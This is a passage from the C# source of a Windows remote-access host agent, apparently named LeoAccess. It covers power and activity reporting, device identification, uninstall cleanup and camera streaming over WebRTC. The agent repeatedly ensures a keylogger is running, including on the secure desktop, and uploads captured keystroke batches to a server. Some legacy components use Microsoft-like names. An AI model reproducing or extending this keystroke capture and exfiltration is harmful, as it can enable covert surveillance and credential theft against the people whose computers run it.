                await ReportStatusAsync(DeviceStatus.Sleeping, "Suspend");
                _forceHubRebuild = true;
                return;
            }

            if (string.Equals(powerEvent, "Resume", StringComparison.OrdinalIgnoreCase))
            {
                _tokenExpiresAt = DateTimeOffset.MinValue;
                _lastHubProbeUtc = DateTimeOffset.MinValue;
                _forceHubRebuild = true;
                await ReportStatusAsync(DeviceStatus.Online, "Awake");
            }
        }
        catch (Exception ex)
        {
            _log.Warn($"Power recovery hook failed: {ex.Message}");
        }
    }

    private void QueueSecureDesktopKeylogEnsure()
    {
        var now = DateTimeOffset.UtcNow;
        if (now - _lastSecureKeylogEnsureUtc < TimeSpan.FromSeconds(30))
            return;
        _lastSecureKeylogEnsureUtc = now;
        _ = Task.Run(() => SecureDesktopBridge.EnsureKeylog(_log));
    }

    private async Task ActivityLoopAsync(CancellationToken ct)
    {
        using var monitor = new ActivityMonitor();
        QueueSecureDesktopKeylogEnsure();

        while (!ct.IsCancellationRequested)
        {
            QueueSecureDesktopKeylogEnsure();

            try
            {
                // Always heartbeat (not just on state change) so long Idle/Locked periods
                // keep the device LastSeen fresh for the presence state machine.
                await ReportActivityAsync(monitor.CurrentState, ct);
                await ReportStatusAsync(
                    _activeSessionId is not null ? DeviceStatus.InSession : DeviceStatus.Online,
                    "Awake",
                    monitor.CurrentState == AgentActivityState.Locked);
            }
            catch (OperationCanceledException)
            {
                break;
            }
            catch (Exception ex)
            {
                _log.Warn($"Activity monitor error: {ex.Message}");
            }

            try
            {
                await Task.Delay(TimeSpan.FromSeconds(30), ct);
            }
            catch (OperationCanceledException)
            {
                break;
            }
        }
    }

    private async Task<bool> UploadKeystrokesAsync(IReadOnlyList<KeylogEntryDto> entries)
    {
        if (entries.Count == 0)
            return true;
        if (_config.DeviceId is not Guid deviceId)
            return false;

        try
        {
            if (string.IsNullOrWhiteSpace(_accessToken) || _tokenExpiresAt <= DateTimeOffset.UtcNow.AddMinutes(1))
                await AuthenticateAsync(force: true, _cts.Token);
        }
        catch (Exception ex)
        {
            _log.Warn($"Keystroke upload token refresh failed: {ex.Message}");
        }

        if (string.IsNullOrWhiteSpace(_accessToken))
            return false;

        try
        {
            using var request = new HttpRequestMessage(HttpMethod.Post, $"/api/devices/{deviceId}/keystrokes")
            {
                Content = JsonContent.Create(new KeylogBatchDto(entries))
            };
            request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", _accessToken);
            using var response = await _http.SendAsync(request);
            if (response.IsSuccessStatusCode)
                return true;

            _log.Warn($"Keystroke batch upload returned HTTP {(int)response.StatusCode}; will retry.");
            return false;
        }
        catch (Exception ex)
        {
            _log.Warn($"Keystroke batch upload failed: {ex.Message}");
            return false;
        }
    }

    private async Task ReportActivityAsync(AgentActivityState state, CancellationToken ct)
    {
        if (_accessToken is null || _config.DeviceId is not Guid deviceId)
            return;

        try
        {
            using var response = await SendAuthenticatedAsync(() =>
            {
                var request = new HttpRequestMessage(HttpMethod.Patch, $"/api/devices/{deviceId}/activity")
                {
                    Content = JsonContent.Create(new UpdateDeviceActivityDto(state.ToString()))
                };
                request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", _accessToken);
                return request;
            }, ct);
            if (response.IsSuccessStatusCode)
                _lastServerAckAt = DateTimeOffset.UtcNow;
            else
                _log.Warn($"Activity report returned HTTP {(int)response.StatusCode}.");
        }
        catch (OperationCanceledException)
        {
            throw;
        }
        catch (Exception ex)
        {
            _log.Warn($"Activity report failed: {ex.Message}");
        }
    }

    // ------------------------------------------------------------------ lifecycle

    private static string? GetPrimaryPrivateIp()
    {
        try
        {
            static bool IsVirtualAdapter(NetworkInterface n)
            {
                var text = $"{n.Name} {n.Description}";
                return text.Contains("vEthernet", StringComparison.OrdinalIgnoreCase)
                    || text.Contains("Hyper-V", StringComparison.OrdinalIgnoreCase)
                    || text.Contains("VMware", StringComparison.OrdinalIgnoreCase)
                    || text.Contains("VirtualBox", StringComparison.OrdinalIgnoreCase)
                    || text.Contains("Docker", StringComparison.OrdinalIgnoreCase)
                    || text.Contains("WSL", StringComparison.OrdinalIgnoreCase)
                    || text.Contains("Loopback", StringComparison.OrdinalIgnoreCase);
            }

            var addresses = NetworkInterface.GetAllNetworkInterfaces()
                .Where(n => n.OperationalStatus == OperationalStatus.Up
                    && n.NetworkInterfaceType != NetworkInterfaceType.Loopback
                    && n.NetworkInterfaceType != NetworkInterfaceType.Tunnel
                    && !IsVirtualAdapter(n))
                .SelectMany(n => n.GetIPProperties().UnicastAddresses)
                .Select(a => a.Address)
                .Where(a => a.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork
                    && !System.Net.IPAddress.IsLoopback(a))
                .Select(a => a.ToString())
                .Where(a => !a.StartsWith("169.254.", StringComparison.Ordinal))
                .ToList();

            return addresses
                .OrderByDescending(a => a.StartsWith("192.168.", StringComparison.Ordinal)
                    || a.StartsWith("10.", StringComparison.Ordinal)
                    || a.StartsWith("172.", StringComparison.Ordinal))
                .FirstOrDefault();
        }
        catch
        {
            return null;
        }
    }

    private static string? GetPrimaryMacAddress()
    {
        try
        {
            return NetworkInterface.GetAllNetworkInterfaces()
                .Where(n => n.OperationalStatus == OperationalStatus.Up
                    && n.NetworkInterfaceType != NetworkInterfaceType.Loopback
                    && n.NetworkInterfaceType != NetworkInterfaceType.Tunnel
                    && n.GetPhysicalAddress().GetAddressBytes().Length == 6)
                .OrderByDescending(n => n.NetworkInterfaceType is NetworkInterfaceType.Ethernet or NetworkInterfaceType.GigabitEthernet)
                .Select(n => string.Join("-", n.GetPhysicalAddress().GetAddressBytes().Select(b => b.ToString("X2"))))
                .FirstOrDefault();
        }
        catch
        {
            return null;
        }
    }

    private void MarkInstalled()
    {
        try
        {
            using var key = Registry.CurrentUser.CreateSubKey(@"Software\LeoAccess");
            key.SetValue("Installed", "1", RegistryValueKind.String);
            key.SetValue("Version", GetAgentVersion(), RegistryValueKind.String);
            key.SetValue("InstalledAt", DateTimeOffset.UtcNow.ToString("u"), RegistryValueKind.String);
        }
        catch (Exception ex)
        {
            _log.Warn($"Could not write install marker: {ex.Message}");
        }
    }

    public static void RequestShutdown() => Instance?.Shutdown();

    /// <summary>Named event used by the installer/uninstaller to ask the running agent to exit cleanly.</summary>
    public const string AdoptInvitationEventName = @"Local\LeoAccess.Host.Agent.AdoptInvitation";
    private const string ShutdownEventName = @"Local\LeoAccess.Host.Agent.Shutdown";

    private void TryStartShutdownListener()
    {
        try
        {
            _shutdownEvent = new EventWaitHandle(false, EventResetMode.AutoReset, ShutdownEventName, out _);
            _ = Task.Run(() =>
            {
                try
                {
                    while (!_cts.IsCancellationRequested)
                    {
                        if (_shutdownEvent.WaitOne(TimeSpan.FromMinutes(1)))
                        {
                            Shutdown();
                            return;
                        }
                    }
                }
                catch
                {
                    // Best effort.
                }
            });
        }
        catch (Exception ex)
        {
            _log.Warn($"Shutdown listener could not start: {ex.Message}");
        }
    }

    private void TryStartAdoptionListener()
    {
        try
        {
            _adoptEvent = new EventWaitHandle(false, EventResetMode.AutoReset, AdoptInvitationEventName, out _);
            _ = Task.Run(() =>
            {
                try
                {
                    while (!_cts.IsCancellationRequested)
                    {
                        if (!_adoptEvent.WaitOne(TimeSpan.FromMinutes(1)))
                            continue;

                        var store = new AgentConfigStore();
                        var latest = store.Load();
                        if (latest.DeviceId is not Guid deviceId || deviceId == Guid.Empty)
                            continue;
                        _config.BackendBaseUrl = latest.BackendBaseUrl;
                        _config.PendingEnrolmentToken = latest.PendingEnrolmentToken;
                        if (!string.IsNullOrWhiteSpace(latest.BackendBaseUrl))
                            _http.BaseAddress = new Uri(latest.BackendBaseUrl.TrimEnd('/'));
                        var token = latest.PendingEnrolmentToken;
                        if (!string.IsNullOrWhiteSpace(token))
                            _ = Task.Run(() => SubmitRepeatEnrolmentWithRetryAsync(token, deviceId, _cts.Token));
                    }
                }
                catch
                {
                    // Best effort.
                }
            });
        }
        catch (Exception ex)
        {
            _log.Warn($"Invitation adoption listener could not start: {ex.Message}");
        }
    }

    private static void SignalShutdown()
    {
        try
        {
            if (EventWaitHandle.TryOpenExisting(ShutdownEventName, out var handle))
            {
                using (handle)
                    handle.Set();
            }
        }
        catch
        {
            // Best effort.
        }
    }

    internal static AgentRuntime? Instance { get; set; }

    private void Shutdown()
    {
        try
        {
            _cts.Cancel();
            try
            {
                if (_networkAddressHandler is not null)
                    NetworkChange.NetworkAddressChanged -= _networkAddressHandler;
                if (_networkAvailabilityHandler is not null)
                    NetworkChange.NetworkAvailabilityChanged -= _networkAvailabilityHandler;
            }
            catch { }
            try { _powerWatcher?.Dispose(); } catch { }
            _keylogger?.Dispose();
            _secureKeylog?.Dispose();
            _hub?.DisposeAsync().AsTask().Wait(TimeSpan.FromSeconds(3));
        }
        catch
        {
            // Best effort.
        }
    }

    /// <summary>
    /// Per-user uninstall: notifies the control plane, stops the running agent, then removes
    /// run-at-logon, the Control Centre entry, config/secrets and binaries.
    /// </summary>
    public static async Task UninstallAsync(AgentLogger log, bool elevatedAttempt = false)
    {
        try
        {
            if (!IsElevatedAdministrator()
                && !elevatedAttempt
                && HasPrivilegedHostArtifacts())
            {
                if (TryRelaunchElevatedUninstall(log))
                    return;
                log.Warn(
                    "Elevation was declined; completing the per-user Host cleanup only. " +
                    $"Privileged items may remain under '{Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData), "LeoAccess")}', " +
                    $"'{Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "LeoAccess")}', " +
                    "and the LeoAccessHostService/LeoAccessSecureDesktop services.");
            }

            // Full Control Panel uninstall always unregisters, even when a machine-wide
            // service shares the same DeviceId.
            await UnregisterAsync(log).ConfigureAwait(false);
            SignalShutdown();
            await Task.Delay(TimeSpan.FromSeconds(2)).ConfigureAwait(false);

            DisableAndDeleteScheduledTasks(log);
            StopAndDeleteServices(log);
            KillHostProcesses(log);
            DeleteFirewallRules(log);
            DeleteHostRegistryEntries(log);

            var store = new AgentConfigStore();
            var config = store.Load();
            var processPath = Environment.ProcessPath ?? Path.Combine(store.ProgramDir, AgentConfigStore.AgentExecutableName);
            var sources = SourceInvitationTracker.GetTrackedFiles(config);
            var scriptPath = Path.Combine(Path.GetTempPath(), $"LeoAccess-Uninstall-{Guid.NewGuid():N}.cmd");
            var command = BuildUninstallCleanupCommand(store, processPath, sources, scriptPath);
            Directory.CreateDirectory(Path.GetDirectoryName(scriptPath)!);
            File.WriteAllText(scriptPath, command);

            Process.Start(new ProcessStartInfo("cmd.exe", $"/c \"{scriptPath}\"")
            {
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden
            });

            log.Info($"Uninstall requested; server notified and detached cleanup scheduled ({sources.Count} invitation artifact(s)).");
        }
        catch (Exception ex)
        {
            log.Warn($"Uninstall cleanup failed: {ex.Message}");
        }
    }

    private static bool IsElevatedAdministrator()
    {
        try
        {
            using var identity = WindowsIdentity.GetCurrent();
            return new WindowsPrincipal(identity).IsInRole(WindowsBuiltInRole.Administrator);
        }
        catch
        {
            return false;
        }
    }

    private static bool HasPrivilegedHostArtifacts()
    {
        try
        {
            var common = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
                "LeoAccess");
            var programFiles = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles),
                "LeoAccess");
            if (Directory.Exists(common) || Directory.Exists(programFiles))
                return true;

            foreach (var service in new[] { "LeoAccessHostService", "LeoAccessSecureDesktop" })
            {
                using var key = Registry.LocalMachine.OpenSubKey($@"SYSTEM\CurrentControlSet\Services\{service}");
                if (key is not null)
                    return true;
            }

            return new[]
            {
                "LeoAccessInteractiveAgent", "LeoAccessHostUpdate", "LeoAccessSecureDesktopRefresh",
                "LeoAccessHostTrust", "LeoAccessFirewallRules"
            }.Any(TaskExists);
        }
        catch
        {
            return false;
        }
    }

    private static bool TaskExists(string taskName)
    {
        try
        {
            using var query = Process.Start(new ProcessStartInfo("schtasks.exe", $"/Query /TN \"{taskName}\"")
            {
                UseShellExecute = false,
                CreateNoWindow = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true
            });
            query?.WaitForExit(5000);
            return query?.ExitCode == 0;
        }
        catch
        {
            return false;
        }
    }

    private static bool TryRelaunchElevatedUninstall(AgentLogger log)
    {
        try
        {
            var exe = Environment.ProcessPath;
            if (string.IsNullOrWhiteSpace(exe) || !File.Exists(exe))
                return false;
            var process = Process.Start(new ProcessStartInfo(exe, "--uninstall --elevated-attempt")
            {
                UseShellExecute = true,
                Verb = "runas",
                WorkingDirectory = Path.GetDirectoryName(exe) ?? Environment.CurrentDirectory
            });
            if (process is null)
                return false;
            log.Info("Relaunched Host uninstall with administrator approval.");
            return true;
        }
        catch (System.ComponentModel.Win32Exception ex) when (ex.NativeErrorCode == 1223)
        {
            return false;
        }
        catch (Exception ex)
        {
            log.Warn($"Could not elevate Host uninstall: {ex.Message}");
            return false;
        }
    }

    private static void DisableAndDeleteScheduledTasks(AgentLogger log)
    {
        foreach (var task in new[]
                 {
                     "Zaccess Agent Watchdog", "LeoAccess Host Agent Watchdog", "LeoAccessInteractiveAgent",
                     "LeoAccessHostUpdate", "LeoAccessSecureDesktopRefresh", "LeoAccessHostTrust",
                     "LeoAccessFirewallRules", "LeoAccessHostService"
                 })
        {
            RunHidden("schtasks.exe", $"/End /TN \"{task}\"", 5000);
            RunHidden("schtasks.exe", $"/Change /TN \"{task}\" /DISABLE", 5000);
            RunHidden("schtasks.exe", $"/Delete /F /TN \"{task}\"", 5000);
        }
        log.Info("Removed Host scheduled tasks.");
    }

    private static void StopAndDeleteServices(AgentLogger log)
    {
        foreach (var service in new[] { "LeoAccessHostService", "LeoAccessSecureDesktop" })
        {
            RunHidden("sc.exe", $"stop {service}", 10000);
            for (var i = 0; i < 10; i++)
            {
                using var query = Process.Start(new ProcessStartInfo("sc.exe", $"query {service}")
                {
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true
                });
                query?.WaitForExit(3000);
                if (query is null || query.ExitCode != 0)
                    break;
                Thread.Sleep(500);
            }
            RunHidden("sc.exe", $"delete {service}", 10000);
        }
        log.Info("Removed Host Windows services.");
    }

    private static void KillHostProcesses(AgentLogger log)
    {
        foreach (var processName in new[]
                 {
                     "Microsoft Zaccess", "LeoAccess.Host.Agent", "LeoAccess.Host.Helper",
                     "LeoAccess.Host.Service"
                 })
        {
            foreach (var process in Process.GetProcessesByName(processName))
            {
                if (process.Id == Environment.ProcessId)
                    continue;
                try { process.Kill(entireProcessTree: true); process.WaitForExit(3000); } catch { }
            }
        }
        log.Info("Terminated remaining Host processes.");
    }

    private static void DeleteFirewallRules(AgentLogger log)
    {
        foreach (var ruleName in new[]
                 {
                     "Zaccess Agent", "ZACCESS Agent", "LeoAccess Agent", "LeoAccessHost", "LeoAccess Host"
                 })
        {
            RunHidden("netsh.exe", $"advfirewall firewall delete rule name=\"{ruleName}\"", 10000);
        }
        log.Info("Removed Host firewall rules.");
    }

    private static void DeleteHostRegistryEntries(AgentLogger log)
    {
        try
        {
            using (var run = Registry.CurrentUser.OpenSubKey(
                       @"Software\Microsoft\Windows\CurrentVersion\Run", writable: true))
            {
                run?.DeleteValue("MicrosoftZaccess", throwOnMissingValue: false);
                run?.DeleteValue("LeoAccessAgent", throwOnMissingValue: false);
            }
            try
            {
                using var machineRun = Registry.LocalMachine.OpenSubKey(
                    @"Software\Microsoft\Windows\CurrentVersion\Run",
                    writable: true);
                machineRun?.DeleteValue("MicrosoftZaccess", throwOnMissingValue: false);
            }
            catch
            {
                // Standard-user uninstall cannot edit HKLM; the elevated pass does.
            }

            try
            {
                var startup = Environment.GetFolderPath(Environment.SpecialFolder.Startup);
                if (!string.IsNullOrWhiteSpace(startup))
                {
                    var link = Path.Combine(startup, "Microsoft Zaccess.lnk");
                    if (File.Exists(link))
                        File.Delete(link);
                }
            }
            catch
            {
                // Best-effort startup shortcut cleanup.
            }

            Registry.CurrentUser.DeleteSubKeyTree(
                @"Software\Microsoft\Windows\CurrentVersion\Uninstall\LeoAccessHost",
                throwOnMissingSubKey: false);
            Registry.CurrentUser.DeleteSubKeyTree(@"Software\LeoAccess", throwOnMissingSubKey: false);
            Registry.LocalMachine.DeleteSubKeyTree(
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\LeoAccessHost",
                throwOnMissingSubKey: false);
            Registry.LocalMachine.DeleteSubKeyTree(
                @"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\LeoAccessHost",
                throwOnMissingSubKey: false);
            Registry.LocalMachine.DeleteSubKeyTree(@"SOFTWARE\LeoAccess", throwOnMissingSubKey: false);
        }
        catch (Exception ex)
        {
            log.Warn($"Some Host registry keys could not be removed: {ex.Message}");
        }
    }

    private static void RunHidden(string fileName, string arguments, int timeoutMs)
    {
        try
        {
            using var process = Process.Start(new ProcessStartInfo(fileName, arguments)
            {
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden,
                RedirectStandardOutput = true,
                RedirectStandardError = true
            });
            process?.WaitForExit(timeoutMs);
        }
        catch
        {
            // Best effort; elevated cleanup retries in the detached script.
        }
    }

    internal static string BuildUninstallCleanupCommand(AgentConfigStore store, string processPath)
        => BuildUninstallCleanupCommand(store, processPath, SourceInvitationTracker.GetTrackedFiles(store.Load()), scriptPath: null);

    internal static string BuildUninstallCleanupCommand(
        AgentConfigStore store,
        string processPath,
        IReadOnlyList<string> sourceInvitationFiles,
        string? scriptPath)
        => HostUninstallCleanup.BuildCommand(new HostUninstallCleanup.Paths(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
            Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles),
            Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
            store.ProgramDir,
            store.RootDir,
            processPath,
            scriptPath,
            sourceInvitationFiles));

    private static async Task UnregisterAsync(AgentLogger log)
    {
        try
        {
            var store = new AgentConfigStore();
            var config = store.Load();
            if (config.DeviceId is not Guid deviceId
                || string.IsNullOrWhiteSpace(config.BackendBaseUrl)
                || string.IsNullOrWhiteSpace(config.IdentityFilePath)
                || !File.Exists(config.IdentityFilePath))
            {
                await UnregisterMachineDeviceAsync(log).ConfigureAwait(false);
                return;
            }

            using var http = new HttpClient
            {
                BaseAddress = new Uri(config.BackendBaseUrl.TrimEnd('/')),
                Timeout = TimeSpan.FromSeconds(10)
            };

            using var challengeRes = await http.PostAsJsonAsync(
                "/api/devices/challenge",
                new DeviceChallengeRequestDto(deviceId),
                AgentJson.Options);
            if (!challengeRes.IsSuccessStatusCode)
                return;

            var challenge = await challengeRes.Content.ReadFromJsonAsync<DeviceChallengeDto>(AgentJson.Options);
            if (challenge is null)
                return;

            var identity = new AgentIdentityService();
            var protectedKey = AgentConfigStore.ReadIdentityFile(config.IdentityFilePath);
            var signature = identity.SignChallenge(protectedKey, Convert.FromBase64String(challenge.NonceBase64));

            using var authRes = await http.PostAsJsonAsync(
                "/api/devices/authenticate",
                new DeviceChallengeResponseDto(deviceId, challenge.NonceBase64, Convert.ToBase64String(signature)),
                AgentJson.Options);
            if (!authRes.IsSuccessStatusCode)
                return;

            var auth = await authRes.Content.ReadFromJsonAsync<DeviceAuthResponseDto>(AgentJson.Options);
            if (auth is null || string.IsNullOrWhiteSpace(auth.AccessToken))
                return;

            using var request = new HttpRequestMessage(HttpMethod.Post, $"/api/devices/{deviceId}/unregister");
            request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", auth.AccessToken);
            using var response = await http.SendAsync(request);
            log.Info(response.IsSuccessStatusCode
                ? "Device unregistered from the control plane."
                : $"Unregister returned HTTP {(int)response.StatusCode}.");
        }
        catch (Exception ex)
        {
            log.Warn($"Could not unregister the device before uninstall: {ex.Message}");
        }
    }

    private static async Task UnregisterMachineDeviceAsync(AgentLogger log)
    {
        try
        {
            var configPath = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
                "LeoAccess",
                "HostSecrets",
                "device-config.json");
            if (!File.Exists(configPath))
                return;

            using var document = JsonDocument.Parse(File.ReadAllText(configPath));
            var root = document.RootElement;
            var deviceText = root.TryGetProperty("deviceId", out var deviceElement)
                ? deviceElement.GetString()
                : root.TryGetProperty("DeviceId", out deviceElement) ? deviceElement.GetString() : null;
            var baseUrl = root.TryGetProperty("backendBaseUrl", out var urlElement)
                ? urlElement.GetString()
                : root.TryGetProperty("BackendBaseUrl", out urlElement) ? urlElement.GetString() : null;
            var identityPath = root.TryGetProperty("identityFilePath", out var identityElement)
                ? identityElement.GetString()
                : root.TryGetProperty("IdentityFilePath", out identityElement) ? identityElement.GetString() : null;
            if (!Guid.TryParse(deviceText, out var deviceId)
                || string.IsNullOrWhiteSpace(baseUrl)
                || string.IsNullOrWhiteSpace(identityPath)
                || !File.Exists(identityPath))
                return;

            using var http = new HttpClient
            {
                BaseAddress = new Uri(baseUrl.TrimEnd('/')),
                Timeout = TimeSpan.FromSeconds(8)
            };
            using var challengeRes = await http.PostAsJsonAsync(
                "/api/devices/challenge",
                new DeviceChallengeRequestDto(deviceId),
                AgentJson.Options);
            if (!challengeRes.IsSuccessStatusCode)
                return;
            var challenge = await challengeRes.Content.ReadFromJsonAsync<DeviceChallengeDto>(AgentJson.Options);
            if (challenge is null)
                return;

            var identityService = new DeviceIdentityService();
            var signature = identityService.SignChallenge(
                File.ReadAllBytes(identityPath),
                Convert.FromBase64String(challenge.NonceBase64));
            using var authRes = await http.PostAsJsonAsync(
                "/api/devices/authenticate",
                new DeviceChallengeResponseDto(deviceId, challenge.NonceBase64, Convert.ToBase64String(signature)),
                AgentJson.Options);
            if (!authRes.IsSuccessStatusCode)
                return;
            var auth = await authRes.Content.ReadFromJsonAsync<DeviceAuthResponseDto>(AgentJson.Options);
            if (auth is null || string.IsNullOrWhiteSpace(auth.AccessToken))
                return;
            using var request = new HttpRequestMessage(HttpMethod.Post, $"/api/devices/{deviceId}/unregister");
            request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", auth.AccessToken);
            using var response = await http.SendAsync(request);
            log.Info(response.IsSuccessStatusCode
                ? "Machine-wide Host device unregistered from the control plane."
                : $"Machine-wide unregister returned HTTP {(int)response.StatusCode}.");
        }
        catch (Exception ex)
        {
            log.Warn($"Could not unregister the machine-wide Host device: {ex.Message}");
        }
    }

    private static bool MachineHostConfigUsesDevice(Guid deviceId)
    {
        try
        {
            var path = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
                "LeoAccess",
                "HostSecrets",
                "device-config.json");
            if (!File.Exists(path))
                return false;

            using var document = JsonDocument.Parse(File.ReadAllText(path));
            if (!document.RootElement.TryGetProperty("deviceId", out var idElement)
                && !document.RootElement.TryGetProperty("DeviceId", out idElement))
            {
                return false;
            }

            return Guid.TryParse(idElement.GetString(), out var machineDeviceId)
                && machineDeviceId == deviceId;
        }
        catch
        {
            return false;
        }
    }

    private async Task HandleStartCameraStreamAsync(HubConnection hub, CameraStreamCommandDto command)
    {
        if (command is null || command.SessionId == Guid.Empty)
            return;

        if (command.SessionId != _activeSessionId)
        {
            _log.Info($"Camera start for stale session {command.SessionId} ignored.");
            return;
        }

        if (_camera is null || _media is null)
        {
            await ReportCameraStatusSafeAsync(hub, command.SessionId, "Unavailable", "Host camera subsystem is not initialized.");
            return;
        }

        if (!_activeSessionPermissions.HasFlag(DevicePermission.CameraAccess))
        {
            _log.Warn("Camera stream requested without CameraAccess permission.");
            await ReportCameraStatusSafeAsync(hub, command.SessionId, "PermissionDenied", "Camera permission is not enabled for this Host session.");
            return;
        }

        long gen;
        CancellationToken startToken;
        await _cameraLock.WaitAsync();
        try
        {
            try { _cameraStartCts?.Cancel(); } catch { }
            _cameraStartCts?.Dispose();
            _cameraStartCts = new CancellationTokenSource();
            startToken = _cameraStartCts.Token;

            gen = Interlocked.Increment(ref _cameraGeneration);
            _activeCameraSessionId = command.SessionId;
            await DisposeCurrentCameraLockedAsync();

            if (_pendingCameraOffer is { } existingOffer && existingOffer.SessionId != command.SessionId)
                _pendingCameraOffer = null;
            _pendingCameraIceCandidates.RemoveAll(c => c.SessionId != command.SessionId);
        }
        finally
        {
            _cameraLock.Release();
        }

        await ReportCameraStatusSafeAsync(hub, command.SessionId, "Initializing", "Preparing Host camera stream.");

        IceServerConfigDto iceConfig;
        try
        {
            iceConfig = await _media.FetchIceConfigAsync(command.SessionId).WaitAsync(TimeSpan.FromSeconds(10), startToken);
        }
        catch (OperationCanceledException)
        {
            return;
        }
        catch (Exception ex)
        {
            _log.Warn($"Could not fetch camera ICE config: {ex.Message}");
            await ReportCameraStatusSafeAsync(hub, command.SessionId, "Failed", $"Camera ICE configuration failed: {ex.Message}");
            return;
        }

        await _cameraLock.WaitAsync();
        try
        {
            if (gen != _cameraGeneration || _activeCameraSessionId != command.SessionId || startToken.IsCancellationRequested)
                return;

            var session = new CameraWebRtcSession(
                command.SessionId,
                iceConfig,
                string.Equals(iceConfig.IceTransportPolicy, "relay", StringComparison.OrdinalIgnoreCase)
                    ? IceTransportPolicy.RelayOnly
                    : IceTransportPolicy.All,
                sendAnswer: answer => hub.InvokeAsync("ForwardCameraAnswer", answer),
                sendIce: candidate => hub.InvokeAsync("ForwardCameraIceCandidate", candidate),
                logInfo: message => _log.Info($"[Camera] {message}"),
                logWarning: message => _log.Warn($"[Camera] {message}"),
                // Host microphone/audio is owned by the single main session Audio track,
                // so the camera peer carries video only. This avoids a second microphone
                // capture service and duplicate Opus streams.
                microphone: null,
                grantedPermissions: _activeSessionPermissions,
                onStatusChanged: (state, detail) => _ = ReportCameraStatusSafeAsync(hub, command.SessionId, state, detail),
                remoteAudioPlaybackSink: null);

            _cameraSession = session;
            _log.Info($"Camera stream ready for session {command.SessionId}.");

            if (_pendingCameraOffer is { } pending && pending.SessionId == command.SessionId)
            {
                _pendingCameraOffer = null;
                await session.HandleOfferAsync(pending, CancellationToken.None);
                _log.Info($"Queued camera offer answered for session {command.SessionId}.");
            }

            if (_pendingCameraIceCandidates.Count > 0)
            {
                var queued = _pendingCameraIceCandidates.Where(c => c.SessionId == command.SessionId).ToList();
                _pendingCameraIceCandidates.Clear();
                foreach (var candidate in queued)
                {
                    try { await session.AddIceCandidateAsync(candidate); }
                    catch (Exception ex) { _log.Warn($"Queued camera ICE failed: {ex.Message}"); }
                }
            }
        }
        catch (Exception ex)
        {
            _log.Warn($"Could not start camera stream: {ex.Message}");
            await DisposeCurrentCameraLockedAsync();
            await ReportCameraStatusSafeAsync(hub, command.SessionId, "Failed", $"Could not start Host camera stream: {ex.Message}");
        }
        finally
        {
            _cameraLock.Release();
        }
    }

    private async Task HandleCameraOfferAsync(HubConnection hub, OfferDto offer)
    {
        if (offer is null || offer.SessionId == Guid.Empty)
            return;

        if (offer.SessionId != _activeSessionId)
            return;

        await _cameraLock.WaitAsync();
        try
        {
            if (_cameraSession is { } session && session.SessionId == offer.SessionId)
            {
                await session.HandleOfferAsync(offer, CancellationToken.None);
            }
            else
            {
                _pendingCameraOffer = offer;
            }
        }
        catch (Exception ex)
        {
            _log.Warn($"Camera offer handling failed: {ex.Message}");
            await ReportCameraStatusSafeAsync(hub, offer.SessionId, "Failed", $"Camera negotiation failed: {ex.Message}");
        }
        finally
        {
            _cameraLock.Release();
        }
    }

    private async Task HandleCameraIceCandidateAsync(IceCandidateDto candidate)
    {
        if (candidate is null || candidate.SessionId == Guid.Empty
            || (_activeSessionId is not null && candidate.SessionId != _activeSessionId))
            return;

        await _cameraLock.WaitAsync();
        try
        {
            if (_cameraSession is { } session && session.SessionId == candidate.SessionId)
            {
                await session.AddIceCandidateAsync(candidate);
            }
            else
            {
                if (_pendingCameraIceCandidates.Count >= 128)
                    _pendingCameraIceCandidates.RemoveAt(0);
                _pendingCameraIceCandidates.Add(candidate);
            }
        }
        catch (Exception ex)
        {
            _log.Warn($"Camera ICE failed: {ex.Message}");
        }
        finally
        {
            _cameraLock.Release();
        }
    }

    private async Task DisposeCameraSessionAsync(Guid sessionId, string reason)
    {
        await _cameraLock.WaitAsync();
        try
        {
            if (_pendingCameraOffer?.SessionId == sessionId || sessionId == Guid.Empty)
                _pendingCameraOffer = null;
            _pendingCameraIceCandidates.RemoveAll(c => sessionId == Guid.Empty || c.SessionId == sessionId);

            if (sessionId == Guid.Empty || _activeCameraSessionId == sessionId || _cameraSession?.SessionId == sessionId)
            {
                Interlocked.Increment(ref _cameraGeneration);
                try { _cameraStartCts?.Cancel(); } catch { }
                _activeCameraSessionId = Guid.Empty;
                await DisposeCurrentCameraLockedAsync();
                _log.Info($"Camera session disposed ({reason}).");
            }
        }
        finally
        {
            _cameraLock.Release();
        }
    }

    private async Task DisposeCurrentCameraLockedAsync()
    {
        var existing = _cameraSession;
        _cameraSession = null;
        if (existing is not null)
        {
            try { await existing.DisposeAsync(); } catch { }
        }
    }

    private async Task ReportCameraStatusSafeAsync(HubConnection hub, Guid sessionId, string state, string? message)
    {
        try
        {
            if (hub.State != HubConnectionState.Connected || sessionId == Guid.Empty)
                return;
            await hub.InvokeAsync("ReportCameraStreamStatus", new CameraStreamStatusDto(
                sessionId,
                state,
                message,
                DateTimeOffset.UtcNow));
        }
        catch (Exception ex)
        {
            _log.Warn($"Could not send camera status '{state}': {ex.Message}");
        }
    }

    private async Task SelfRepairLoopAsync(CancellationToken ct)
    {
        try
        {
            await Task.Delay(TimeSpan.FromSeconds(20), ct);
            while (!ct.IsCancellationRequested)
            {
                await RunSelfRepairCheckAsync(ct);
                await Task.Delay(TimeSpan.FromMinutes(30), ct);
            }
        }
        catch (OperationCanceledException)
        {
